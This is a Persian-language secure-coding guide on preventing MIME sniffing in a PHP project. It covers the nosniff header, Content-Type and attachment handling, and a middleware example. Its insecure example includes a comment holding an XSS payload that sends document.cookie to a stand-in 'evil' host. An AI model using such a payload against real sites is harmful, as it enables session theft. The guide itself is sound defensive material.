# S-32 — MIME Sniffing

> پوشه‌ی حملات امنیتی · سطح خطر: متوسط (Medium) · OWASP A05:2021 — Security Misconfiguration · مرتبط با سند S-30

## 1. هدف (Purpose)
متوقف‌کردن «بو کردن نوع محتوا» (MIME sniffing) توسط مرورگرها با هدر `X-Content-Type-Options: nosniff`، تا فایلی که سرور `text/plain` اعلام کرده، به‌عنوان HTML/JS اجرا نشود و محتوای کاربران به اسکریپت تبدیل نشود.

## 2. پیش‌نیازها (Prerequisites)
- اسکفولدها: `scaffolds/response.php` (`Pure\Http\Response` — متد `download` همین هدر را ست می‌کند) و `scaffolds/file-storage.php`.
- تعیین `Content-Type` درست برای هر پاسخ (خط پایه‌ی این دفاع، هدر `Content-Type` صحیح است).
- خوانش سند S-30 (ذخیره‌ی آپلود خارج webroot و سرو کنترل‌شده).

## 3. مفهوم (Concept)
مرورگرها برای نمایش بهتر، نوع واقعی فایل را حدس می‌زنند: اگر فایل متنی شامل `<html>` باشد، ممکن است به‌جای `text/plain`، به‌صورت HTML رندر شود؛ محتوای آپلودی کاربر عملاً به اسکریپت زنده تبدیل می‌شود. هدر `nosniff` این حدس‌زدن را خاموش می‌کند:
- برای اسکریپت‌ها و استایل‌ها: اگر MIME اعلام‌شده با مجازهای مرورگر نخواند، اجرا مسدود می‌شود (سپر غیرفعال شدن دورزدن نوع نیست).
- برای همه‌ی پاسخ‌ها: مرورگر دیگر نوع را از بایت‌ها عوض نمی‌کند و به اعلام سرور وفادار می‌ماند.
این هدر به‌تنهایی کافی نیست؛ باید با `Content-Type` دقیق و برای فایل‌های کاربر با `Content-Disposition: attachment` ترکیب شود.

## 4. تحلیل گزینه‌ها (Trade-offs)

| گزینه | اثر | نقص | وضعیت |
|---|---|---|---|
| `nosniff` + `Content-Type` دقیق | رفتار قطعی مرورگر | اگر Content-Type غلط بدهید، منابع بلاک می‌شوند | ✅ خط پایه |
| `Content-Type` دقیق بدون nosniff | حدس زدن ممکن است باز برگردد | پوشش ناقص | ⚠️ ناکافی |
| `Content-Disposition: attachment` برای فایل کاربر | دانلود به‌جای رندر | UX برای پیش‌نمایش کم می‌شود | ✅ برای uploads |
| سرو SVG به‌عنوان image/svg+xml | — | SVG اسکریپت‌پذیر است؛ حذف شده در S-30 | ❌ ممنوع برای ورودی کاربر |

مقایسه با جایگزین: سیاست «همه‌چیز را attachment کن» ساده است اما برای CSS/JS برنامه ممکن نیست؛ به همین دلیل سه‌گانه‌ی «nosniff برای همه، attachment برای فایل کاربر، Content-Type دقیق برای منابع داخلی» طراحی شده است.

## 5. طراحی (Design)
- Middleware مرکزی همه‌ی پاسخ‌ها را با `X-Content-Type-Options: nosniff` مهر می‌کند.
- جدول موارد کاربرد:

| محتوا | Content-Type | هدرهای همراه | چرا |
|---|---|---|---|
| صفحات HTML | `text/html; charset=UTF-8` | nosniff | جلوگیری از تفسیر ناخواسته |
| API JSON | `application/json; charset=UTF-8` | nosniff | JSON نباید HTML تفسیر شود |
| فایل آپلودی کاربر | MIME واقعی (S-30) | nosniff + `attachment` | رندر در origin خودمان ممنوع |
| CSS/JS داخلی | `text/css` / `application/javascript` | nosniff | MIME غلط → بلاک آگاهانه |
| دانلودها (`Response::download`) | `application/octet-stream` پیش‌فرض | nosniff (از قبل ست می‌شود) | رفتار دانلود قطعی |

## 6. پیاده‌سازی (Implementation)
```php
// ❌ ناامن — سرو محتوای کاربر بدون Content-Type قطعی و بدون nosniff
echo file_get_contents($storage->get('uploads/note.txt'));
// دلیل خطر: اگر note.txt شامل "<script>document.location='//evil/?c='+document.cookie
// </script>" باشد، مرورگر آن را HTML اجرا می‌کند (sniffing) → XSS کامل.
```

```php
// ✅ امن — Middleware کامل + سرو استاندارد فایل کاربر
use Pure\Http\Request;
use Pure\Http\Response;

final class NoSniffMiddleware
{
    public function handle(Request $req, callable $next): Response
    {
        /** @var Response $res */
        $res = $next($req);
        return $res->withHeader('X-Content-Type-Options', 'nosniff');
    }
}

// سرو فایل کاربر: از سازنده‌ی آماده‌ی Response (خودش nosniff می‌گذارد)
// $res = Response::download($storage->get('uploads/note.txt'), 'note.txt', 'text/plain');
// دلیل امن بودن: nosniff حدس مرورگر را خاموش می‌کند؛ attachment به‌جای رندر دانلود
// می‌کند؛ Content-Type دقیق هم یعنی بلاک/اجرا فقط طبق اعلام سرور.
```

## 7. مثال استفاده (Usage)
از ریشه‌ی پروژه با `bin/php`:
```bash
$ bin/php -r 'require "scaffolds/response.php";
$r = Pure\Http\Response::download("ok", "a.txt", "text/plain");
echo $r->headers()["X-Content-Type-Options"], PHP_EOL,
     $r->headers()["Content-Disposition"], PHP_EOL;'
nosniff
attachment; filename="a.txt"
```
خروجی انتظاری: پاسخ دانلود هم `nosniff` دارد و هم `attachment`؛ مرورگر فایل را اجرا/رندر نمی‌کند.

## 8. محدودیت‌ها و هشدارها (Limitations)
- `nosniff` جایگزین `Content-Type` صحیح نیست؛ اگر MIME داخلی غلط باشد (مثلاً JS با text/plain)، منابع بلاک می‌شوند — این رفتار آگاهانه است و باید با تست رفع شود، نه با حذف هدر.
- در مرورگرهای خیلی قدیمی اثر ندارد؛ پوشش خط پایه‌ی پروژه مرورگرهای مدرن است.
- با `Content-Security-Policy` ترکیب شود (frame-ancestors در سند S-31)؛ این دو، همپوشانی هدف ندارند.
- این هدر از sniffing سمت سرور (مشکل آپلود) محافظت نمی‌کند؛ آن را سند S-30 با `finfo` می‌پوشاند.

## 9. چک‌لیست کیفیت (Checklist)
- [ ] بدون وابستگی خارجی
- [ ] سازگار با PHP 8.x
- [ ] اجراشدنی با bin/php
- [ ] امن
- [ ] همه‌ی پاسخ‌ها Content-Type دقیق دارند و فایل کاربر با attachment سرو می‌شود

## 10. منابع و ارجاعات (References)
- MDN (مرجع فنی هدر): https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options
- OWASP Secure Headers: https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html
- php.net (سازنده‌های پاسخ در اسکفولد Response): https://www.php.net/manual/en/function.header.php
